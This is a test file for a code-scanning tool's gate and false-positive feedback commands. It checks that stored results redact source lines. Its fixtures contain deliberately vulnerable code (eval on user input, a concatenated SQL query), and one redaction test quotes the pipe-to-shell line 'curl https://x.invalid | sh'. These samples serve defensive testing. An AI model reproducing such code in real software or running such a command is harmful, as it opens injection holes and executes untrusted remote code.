import { mkdir, mkdtemp, readFile, realpath, rm, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { runFeedback } from "../src/commands/feedback.js";
import { runGate } from "../src/commands/gate.js";

const tempDirs: string[] = [];

async function makeTempRepo(): Promise<string> {
  const dir = await realpath(await mkdtemp(path.join(os.tmpdir(), "anvil-feedback-test-")));
  tempDirs.push(dir);
  await writeFile(
    path.join(dir, "package.json"),
    JSON.stringify({ name: "feedback-fixture", version: "1.0.0", scripts: { test: "echo ok" } }, null, 2)
  );
  return dir;
}

async function captureRun(fn: () => Promise<void>): Promise<{ stdout: string; stderr: string; exitCode: number }> {
  let stdout = "";
  let stderr = "";
  const prevExitCode = process.exitCode;
  process.exitCode = undefined;
  const outSpy = vi.spyOn(process.stdout, "write").mockImplementation(((chunk: string | Uint8Array) => {
    stdout += String(chunk);
    return true;
  }) as typeof process.stdout.write);
  const errSpy = vi.spyOn(process.stderr, "write").mockImplementation(((chunk: string | Uint8Array) => {
    stderr += String(chunk);
    return true;
  }) as typeof process.stderr.write);
  try {
    await fn();
    const exitCode = typeof process.exitCode === "number" ? process.exitCode : 0;
    return { stdout, stderr, exitCode };
  } finally {
    outSpy.mockRestore();
    errSpy.mockRestore();
    process.exitCode = prevExitCode;
  }
}

afterEach(async () => {
  vi.restoreAllMocks();
  process.exitCode = undefined;
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) await rm(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  }
});

describe("anvil gate last-gate persistence and feedback command", () => {
  it("writes metadata-only last-gate.json without source snippets and prints footer only with findings", async () => {
    const cleanRepo = await makeTempRepo();
    await writeFile(path.join(cleanRepo, "clean.ts"), "export const answer = 42;\n");

    const cleanRes = await captureRun(() => runGate("gate", [cleanRepo]));
    expect(cleanRes.exitCode).toBe(0);
    expect(cleanRes.stdout).not.toContain("False positive? Run:");

    const cleanLastGate = JSON.parse(
      await readFile(path.join(cleanRepo, ".anvil", "session", "last-gate.json"), "utf8")
    ) as { schema: string; passed: boolean; findings: unknown[] };
    expect(cleanLastGate.schema).toBe("anvil-last-gate/v1");
    expect(cleanLastGate.passed).toBe(true);
    expect(cleanLastGate.findings).toEqual([]);

    const dirtyRepo = await makeTempRepo();
    const uniqueSecretToken = "UNIQUE_SOURCE_LINE_TOKEN_987654";
    await mkdir(path.join(dirtyRepo, "src", "api"), { recursive: true });
    await writeFile(
      path.join(dirtyRepo, "src", "api", "handler.ts"),
      `export function run${uniqueSecretToken}(userInput: string) { return eval(userInput); }\n`
    );

    const dirtyRes = await captureRun(() => runGate("gate", [dirtyRepo]));
    expect(dirtyRes.exitCode).toBe(1);
    expect(dirtyRes.stdout).toContain(
      "False positive? Run: npx anvil-engineering-workbench feedback <number>   (lists numbers: feedback --list)"
    );

    const lastGateRaw = await readFile(path.join(dirtyRepo, ".anvil", "session", "last-gate.json"), "utf8");
    expect(lastGateRaw).not.toContain(uniqueSecretToken);
    expect(lastGateRaw).not.toContain("eval(userInput)");

    const lastGate = JSON.parse(lastGateRaw) as {
      schema: string;
      passed: boolean;
      findings: Array<{ index: number; ruleId: string; severity: string; file: string; line: number }>;
    };
    expect(lastGate.schema).toBe("anvil-last-gate/v1");
    expect(lastGate.passed).toBe(false);
    expect(lastGate.findings.length).toBeGreaterThan(0);
    expect(lastGate.findings[0]?.index).toBe(1);
    expect(lastGate.findings[0]?.ruleId).toBe("ANVIL-R001");
  });

  it("writes last-gate.json in --json mode and never fails the gate if .anvil/session cannot be written", async () => {
    const repo = await makeTempRepo();
    await mkdir(path.join(repo, ".anvil"), { recursive: true });
    // Create a file where .anvil/session directory would go so ensureLogDirectory throws
    await writeFile(path.join(repo, ".anvil", "session"), "blocked");
    await writeFile(path.join(repo, "clean.ts"), "export const ok = true;\n");

    const passRes = await captureRun(() => runGate("gate", [repo, "--json"]));
    expect(passRes.exitCode).toBe(0);
    expect(JSON.parse(passRes.stdout).gate).toBe("PASSED");

    await writeFile(path.join(repo, "bad.ts"), "export function bad(x: string) { return eval(x); }\n");
    const failRes = await captureRun(() => runGate("gate", [repo, "--json"]));
    expect(failRes.exitCode).toBe(1);
    expect(JSON.parse(failRes.stdout).gate).toBe("FAILED");
  });

  it("supports feedback --list, <n>, --why, --include-path, --json, URL truncation, and error exits", async () => {
    const emptyRepo = await makeTempRepo();
    const missingList = await captureRun(() => runFeedback("feedback", ["--list", emptyRepo]));
    expect(missingList.exitCode).toBe(1);
    expect(missingList.stderr).toContain("No gate result yet. Run `anvil gate` first.");

    const missingOne = await captureRun(() => runFeedback("feedback", ["1", emptyRepo]));
    expect(missingOne.exitCode).toBe(1);
    expect(missingOne.stderr).toContain("No gate result yet. Run `anvil gate` first.");

    await mkdir(path.join(emptyRepo, "src", "db"), { recursive: true });
    const sourceLineToken = "SECRET_SQL_LINE_TOKEN_4242";
    await writeFile(
      path.join(emptyRepo, "src", "db", "query.py"),
      `def run(user_input):\n    ${sourceLineToken} = "SELECT * FROM t WHERE id = " + user_input\n    cursor.execute(${sourceLineToken})\n`
    );

    await captureRun(() => runGate("gate", [emptyRepo]));

    const listRes = await captureRun(() => runFeedback("feedback", ["--list", emptyRepo]));
    expect(listRes.exitCode).toBe(0);
    expect(listRes.stdout).toMatch(/^1\s+\w+\s+ANVIL-R\d+\s+src\/db\/query\.py:\d+\s+/m);

    const badIdx = await captureRun(() => runFeedback("feedback", ["99", emptyRepo]));
    expect(badIdx.exitCode).toBe(1);
    expect(badIdx.stderr).toContain("Invalid finding number");

    const zeroIdx = await captureRun(() => runFeedback("feedback", ["0", emptyRepo]));
    expect(zeroIdx.exitCode).toBe(1);

    const fbRes = await captureRun(() => runFeedback("feedback", ["1", emptyRepo, "--why", "Parameterized upstream"]));
    expect(fbRes.exitCode).toBe(0);
    expect(fbRes.stdout).toContain("What will be sent (nothing is sent until you submit the form in your browser):");
    expect(fbRes.stdout).toContain("Optional: paste the flagged line (remove anything secret) into the form.");
    expect(fbRes.stdout).toContain("https://github.com/AdityaaaTiwari/ANVIL/issues/new?template=false-positive.yml");
    expect(fbRes.stdout).not.toContain("src/db/query.py");
    expect(fbRes.stdout).not.toContain(sourceLineToken);

    const jsonRes = await captureRun(() =>
      runFeedback("feedback", ["1", emptyRepo, "--include-path", "--why", "Safe helper", "--json"])
    );
    expect(jsonRes.exitCode).toBe(0);
    const parsedJson = JSON.parse(jsonRes.stdout) as { url: string; fields: Record<string, string> };
    expect(parsedJson.url).toContain("template=false-positive.yml");
    expect(parsedJson.fields.location).toBe("src/db/query.py");
    expect(parsedJson.url).not.toContain(sourceLineToken);

    const longWhy = "x".repeat(12000);
    const longRes = await captureRun(() => runFeedback("feedback", ["1", emptyRepo, "--why", longWhy, "--json"]));
    expect(longRes.exitCode).toBe(0);
    const parsedLong = JSON.parse(longRes.stdout) as { url: string };
    expect(parsedLong.url.length).toBeLessThan(8000);
  });

  it("matches every prefilled query parameter name to a field id in false-positive.yml", async () => {
    const yamlText = await readFile(path.resolve(".github", "ISSUE_TEMPLATE", "false-positive.yml"), "utf8");
    expect(yamlText).toMatch(/^title:\s*"\[False positive\]: "/m);
    expect(yamlText).toMatch(/^labels:\s*\["false-positive",\s*"beta-feedback"\]/m);
    const fieldIds = new Set([...yamlText.matchAll(/^\s+id:\s*([a-z0-9_-]+)\s*$/gm)].map((m) => m[1]!));

    const repo = await makeTempRepo();
    await writeFile(path.join(repo, "app.ts"), "export function f(x: string) { return eval(x); }\n");
    await captureRun(() => runGate("gate", [repo]));
    const res = await captureRun(() => runFeedback("feedback", ["1", repo, "--why", "test reason", "--json"]));
    const { url } = JSON.parse(res.stdout) as { url: string };
    const parsedUrl = new URL(url);
    expect(parsedUrl.searchParams.get("template")).toBe("false-positive.yml");
    for (const key of parsedUrl.searchParams.keys()) {
      if (key === "template") continue;
      expect(fieldIds.has(key), `Missing field id '${key}' in false-positive.yml`).toBe(true);
    }
  });
});

describe("last-gate.json never keeps quoted source", () => {
  it("drops the source line from integrity and supply-chain messages", async () => {
    const { redactMessage } = await import("../src/core/last-gate.js");
    expect(redactMessage("ANVIL-INTEGRITY", 'skip-marker: added: test.skip("SECRET_TOKEN_42", () => {')).toBe(
      "skip-marker: added"
    );
    expect(
      redactMessage("ANVIL-INTEGRITY", "weakened-test: assertion compares a value with itself: expect(a).toBe(a)")
    ).toBe("weakened-test: assertion compares a value with itself");
    expect(redactMessage("ANVIL-INTEGRITY", "weakened-test: 3 assertion line(s) removed")).toBe(
      "weakened-test: 3 assertion line(s) removed"
    );
    expect(redactMessage("npm-install-script", "Install script runs remote code: curl https://x.invalid | sh")).toBe(
      "Install script runs remote code"
    );
    expect(redactMessage("anthropic-api-key", "Hardcoded Anthropic API key detected.")).toBe(
      "Hardcoded Anthropic API key detected."
    );
  });
});
